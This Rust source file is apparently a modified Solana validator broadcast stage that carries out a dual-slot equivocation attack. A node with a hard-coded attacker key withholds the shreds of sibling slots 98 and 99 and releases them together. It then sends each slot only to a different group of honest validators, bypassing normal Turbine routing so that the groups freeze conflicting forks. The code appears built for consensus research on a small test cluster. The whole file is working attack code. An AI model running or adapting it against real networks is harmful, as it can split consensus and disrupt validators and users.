use {
    super::*,
    crate::cluster_nodes::ClusterNodesCache,
    crossbeam_channel::Sender,
    solana_hash::Hash,
    solana_keypair::Keypair,
    solana_ledger::shred::{ProcessShredsStats, ReedSolomonCache, Shred, Shredder},
    solana_pubkey::Pubkey,
    solana_signer::Signer,
    std::{
        collections::{HashMap, HashSet},
        str::FromStr,
        sync::Mutex,
    },
};

// Phase 1 simultaneous-release cache. Attacker withholds slot 98 and slot 99
// shreds locally until slot 99's LAST_SHRED_IN_SLOT is produced, then
// releases both slots' shreds in one broadcast batch. This collapses the
// inter-slot delay window during which gossip vote propagation would
// otherwise let H2 learn about slot 98 (or vice versa) before freezing its
// own sibling.
#[derive(Default)]
struct Phase1WithholdCache {
    by_slot: HashMap<Slot, Vec<Shred>>,
    have_slot_99_last: bool,
}

static PHASE1_CACHE: std::sync::OnceLock<Mutex<Phase1WithholdCache>> =
    std::sync::OnceLock::new();

fn phase1_cache() -> &'static Mutex<Phase1WithholdCache> {
    PHASE1_CACHE.get_or_init(|| Mutex::new(Phase1WithholdCache::default()))
}


#[derive(PartialEq, Eq, Clone, Debug)]
pub enum DualSlotPartition {
    /// Specify both groups by pubkeys explicitly
    GroupPubkeys {
        group_a: Vec<Pubkey>,
        group_b: Vec<Pubkey>,
    },
}

#[derive(Clone, Debug)]
pub struct BroadcastDualSlotConfig {
    /// How to partition nodes into two groups for dual slot broadcasting
    pub partition: DualSlotPartition,
    /// If passed `Some(receiver)`, will signal all the dual slot broadcasts via the given receiver
    pub dual_slot_sender: Option<Sender<(Slot, Slot)>>, // (slot_a, slot_b)
}

// Chain C grows by attacker's natural leader windows (with PoH locked to the
// relevant subtree via SOLANA_FORK_ABSTAIN_LOCK_FORK), and its blocks are
// broadcast normally — no shred-level withholding. Phase 3 is just a strategy
// switch (Abstain → VoteOnChainB / VoteOnChainC) inside fork_choice. This file
// therefore only retains the Phase 1 dual-slot routing logic.

#[derive(Clone)]
pub(super) struct BroadcastDualSlotRun {
    config: BroadcastDualSlotConfig,
    // Base fields from StandardBroadcastRun
    slot: Slot,
    parent: Slot,
    chained_merkle_root: Hash,
    carryover_entry: Option<WorkingBankEntry>,
    next_shred_index: u32,
    next_code_index: u32,
    completed: bool,
    process_shreds_stats: ProcessShredsStats,
    shred_version: u16,
    cluster_nodes_cache: Arc<ClusterNodesCache<BroadcastStage>>,
    reed_solomon_cache: Arc<ReedSolomonCache>,

    attacker_pubkey: Pubkey, // Attacker public key
}

impl BroadcastDualSlotRun {
    pub(super) fn new(shred_version: u16, config: BroadcastDualSlotConfig) -> Self {
        let cluster_nodes_cache = Arc::new(ClusterNodesCache::<BroadcastStage>::new(
            CLUSTER_NODES_CACHE_NUM_EPOCH_CAP,
            CLUSTER_NODES_CACHE_TTL,
        ));
        Self {
            config,
            slot: Slot::MAX,
            parent: Slot::MAX,
            chained_merkle_root: Hash::default(),
            carryover_entry: None,
            next_shred_index: 0,
            next_code_index: 0,
            completed: true,
            process_shreds_stats: ProcessShredsStats::default(),
            shred_version,
            cluster_nodes_cache,
            reed_solomon_cache: Arc::<ReedSolomonCache>::default(),

            // Initialize dual slot attack fields
            attacker_pubkey: Pubkey::from_str("AqEWUK8pdsfY2CTrBQLGS8w8ndMeuFcDpCkFwWaicaLL")
                .unwrap(),
        }
    }

    /// Phase 1 sibling dual-slot: attacker is the leader of both slot 98 and
    /// slot 99, and replay_stage forces both their parents to slot 97 (so 98
    /// and 99 are siblings of slot 97, NOT a 97→98→99 chain). The broadcast
    /// stage then routes each sibling to a different honest group:
    ///   - slot 98 shreds → Group A (H1, larger weight) — chain A root
    ///   - slot 99 shreds → Group B (H2, smaller weight) — chain B root
    ///
    /// Routing chosen so that attacker's PoH (which naturally tracks the
    /// later sibling, slot 99) lands on the smaller-weight side. chain C
    /// then grows as a sibling of chain B under slot 99.
    fn should_intercept_slot(&mut self, slot: Slot, keypair: &Keypair) -> (bool, bool) {
        if keypair.pubkey() != self.attacker_pubkey {
            return (false, false);
        }
        if slot == 98 {
            info!("🎯 Phase 1 sibling: slot 98 → Group A (H1) only (parent=97)");
            return (true, false);
        } else if slot == 99 {
            info!("🎯 Phase 1 sibling: slot 99 → Group B (H2) only (parent=97)");
            return (true, true);
        }
        (false, false)
    }

}

impl BroadcastRun for BroadcastDualSlotRun {
    fn run(
        &mut self,
        keypair: &Keypair,
        blockstore: &Blockstore,
        receiver: &Receiver<WorkingBankEntry>,
        socket_sender: &Sender<(Arc<Vec<Shred>>, Option<BroadcastShredBatchInfo>)>,
        blockstore_sender: &Sender<(Arc<Vec<Shred>>, Option<BroadcastShredBatchInfo>)>,
    ) -> Result<()> {
        // 1) Receive slot data
        let receive_results = broadcast_utils::recv_slot_entries(
            receiver,
            &mut self.carryover_entry,
            &mut self.process_shreds_stats,
        )?;
        let bank = receive_results.bank.clone();
        let last_tick_height = receive_results.last_tick_height;

        // 2) Check if this is a new slot
        if bank.slot() != self.slot {
            self.slot = bank.slot();
            self.parent = bank.parent().unwrap().slot();
            self.chained_merkle_root = broadcast_utils::get_chained_merkle_root_from_parent(
                bank.slot(),
                bank.parent_slot(),
                blockstore,
            )
            .unwrap();
            self.next_shred_index = 0;
            self.next_code_index = 0;
            self.completed = false;

            info!("🆕 New slot {} starting processing", bank.slot());
        }

        if receive_results.entries.is_empty() {
            return Ok(());
        }

        // 3) Create shreds
        let shredder = Shredder::new(
            bank.slot(),
            bank.parent().unwrap().slot(),
            (bank.tick_height() % bank.ticks_per_slot()) as u8,
            self.shred_version,
        )
        .expect("Expected to create a new shredder");

        let (data_shreds, coding_shreds) = shredder.entries_to_shreds(
            keypair,
            &receive_results.entries,
            last_tick_height == bank.max_tick_height(),
            Some(self.chained_merkle_root),
            self.next_shred_index,
            self.next_code_index,
            true, // merkle_variant
            &self.reed_solomon_cache,
            &mut self.process_shreds_stats,
        );

        // Update state
        if let Some(shred) = data_shreds.iter().max_by_key(|shred| shred.index()) {
            self.chained_merkle_root = shred.merkle_root().unwrap();
        }
        self.next_shred_index += data_shreds.len() as u32;
        if let Some(index) = coding_shreds.iter().map(Shred::index).max() {
            self.next_code_index = index + 1;
        }

        // 5) Send normally to blockstore and socket (transmit will handle interception)
        let data_shreds = Arc::new(data_shreds);
        blockstore_sender.send((data_shreds.clone(), None))?;
        socket_sender.send((data_shreds, None))?;

        Ok(())
    }

    fn transmit(
        &mut self,
        receiver: &TransmitReceiver,
        cluster_info: &ClusterInfo,
        sock: &UdpSocket,
        bank_forks: &RwLock<BankForks>,
        _quic_endpoint_sender: &AsyncSender<(SocketAddr, Bytes)>,
    ) -> Result<()> {
        let (shreds, _) = receiver.recv()?;
        if shreds.is_empty() {
            return Ok(());
        }

        let slot = shreds.first().unwrap().slot();

        // 🎯 Phase 1 sibling dual-slot: attacker routes slot 98 to Group A and
        // slot 99 to Group B.
        let (_should_intercept, _legacy_is_99) =
            self.should_intercept_slot(slot, &cluster_info.keypair());

        // 🛑 Phase 1 simultaneous release: attacker caches slot 98 / 99 shreds
        // until slot 99's LAST_SHRED_IN_SLOT arrives, then releases both at
        // once. Prevents H1 from voting on slot 98 (and gossip-leaking it to
        // H2) before H2 freezes its sibling slot 99.
        let is_attacker = cluster_info.keypair().pubkey() == self.attacker_pubkey;
        let merged_release: Option<Arc<Vec<Shred>>> = if is_attacker && (slot == 98 || slot == 99)
        {
            let mut cache = phase1_cache().lock().unwrap();
            cache.by_slot.entry(slot).or_default().extend(shreds.iter().cloned());
            if slot == 99 && shreds.iter().any(|s| s.last_in_slot()) {
                cache.have_slot_99_last = true;
            }
            if cache.have_slot_99_last
                && cache.by_slot.contains_key(&98)
                && cache.by_slot.contains_key(&99)
            {
                let mut all = Vec::new();
                if let Some(s98) = cache.by_slot.remove(&98) {
                    info!("🚀 Phase 1 release: slot 98 → Group A ({} shreds)", s98.len());
                    all.extend(s98);
                }
                if let Some(s99) = cache.by_slot.remove(&99) {
                    info!("🚀 Phase 1 release: slot 99 → Group B ({} shreds)", s99.len());
                    all.extend(s99);
                }
                cache.have_slot_99_last = false;
                Some(Arc::new(all))
            } else {
                info!(
                    "🛑 Phase 1 withhold: slot {} cached ({} new, awaiting slot 99 LAST)",
                    slot, shreds.len()
                );
                return Ok(());
            }
        } else {
            None
        };
        let shreds = merged_release.unwrap_or(shreds);

        // 📡 Send to network
        info!(
            "📡 Sending slot {} to network ({} shreds total)",
            slot,
            shreds.len()
        );

        let (root_bank, working_bank) = {
            let bank_forks = bank_forks.read().unwrap();
            (bank_forks.root_bank(), bank_forks.working_bank())
        };

        // Create node grouping
        let (group_a, group_b): (HashSet<Pubkey>, HashSet<Pubkey>) = {
            let DualSlotPartition::GroupPubkeys { group_a, group_b } = &self.config.partition;
            (
                group_a.iter().cloned().collect(),
                group_b.iter().cloned().collect(),
            )
        };

        // Get cluster node information
        let cluster_nodes =
            self.cluster_nodes_cache
                .get(slot, &root_bank, &working_bank, cluster_info);
        let socket_addr_space = cluster_info.socket_addr_space();

        // Collect shreds to send.
        let all_shreds = shreds.to_vec();

        let mut packets = Vec::new();

        // Diagnostic: for the first few shreds of slot 98 / 99, dump the
        // turbine shuffle order. This shows which honest node will receive
        // the shred from attacker first (layer 1) and who their downstream
        // children are (layer 2+) — i.e. who the cluster's retransmit_stage
        // will forward each shred to.
        if shreds.first().map_or(false, |s| s.slot() == 98 || s.slot() == 99)
            && cluster_info.keypair().pubkey() == self.attacker_pubkey
        {
            for shred in shreds.iter().take(3) {
                let order = cluster_nodes
                    .dump_shuffle_for_shred(&cluster_info.id(), &shred.id());
                let names: Vec<String> = order
                    .iter()
                    .map(|pk| {
                        let s = pk.to_string();
                        format!("{}…{}", &s[..4], &s[s.len() - 4..])
                    })
                    .collect();
                info!(
                    "🌳 turbine tree slot {} shred_id {:?}: leader → {:?}",
                    shred.slot(),
                    shred.id(),
                    names
                );
            }
        }

        // Process shreds from different slots separately. For slots 98 and 99
        // (Phase 1 sibling slots) we send EVERY shred unconditionally to all
        // members of the target group. The default Turbine `children_count`
        // filter is unsafe in tiny clusters (3 nodes) — it routes most shreds
        // away, leaving the target group unable to freeze the bank for
        // minutes. Reliable delivery to the target group is essential for
        // Phase 1 deadlock to actually take hold.
        for shred in all_shreds.iter() {
            if shred.slot() == 98 {
                // slot 98 → Group A (H1) only — chain A root
                for pubkey in group_a.iter() {
                    if let Some(node) = cluster_nodes.get_broadcast_peer_pubkey(pubkey) {
                        if let Some(tvu_addr) = node.tvu(Protocol::UDP) {
                            if socket_addr_space.check(&tvu_addr) {
                                packets.push((shred.payload(), tvu_addr));
                            }
                        }
                    }
                }
            } else if shred.slot() == 99 {
                // slot 99 → Group B (H2) only — chain B / chain C root
                for pubkey in group_b.iter() {
                    if let Some(node) = cluster_nodes.get_broadcast_peer_pubkey(pubkey) {
                        if let Some(tvu_addr) = node.tvu(Protocol::UDP) {
                            if socket_addr_space.check(&tvu_addr) {
                                packets.push((shred.payload(), tvu_addr));
                            }
                        }
                    }
                }
            } else {
                // Other slots: send normally to all nodes
                if let Some(node) = cluster_nodes.get_broadcast_peer(&shred.id()) {
                    if let Some(tvu_addr) = node.tvu(Protocol::UDP) {
                        if socket_addr_space.check(&tvu_addr) {
                            debug!(
                                "🎯 {} sending normal shred to all nodes {}",
                                shred.slot(),
                                node.pubkey()
                            );
                            packets.push((shred.payload(), tvu_addr));
                        }
                    }
                }
            }
        }

        let result =
            batch_send(sock, packets).map_err(|SendPktsError::IoError(err, _)| Error::Io(err));

        result
    }

    fn record(&mut self, receiver: &RecordReceiver, blockstore: &Blockstore) -> Result<()> {
        let (all_shreds, _) = receiver.recv()?;
        blockstore
            .insert_shreds(all_shreds.to_vec(), None, true)
            .expect("Failed to insert shreds in blockstore");
        Ok(())
    }
}
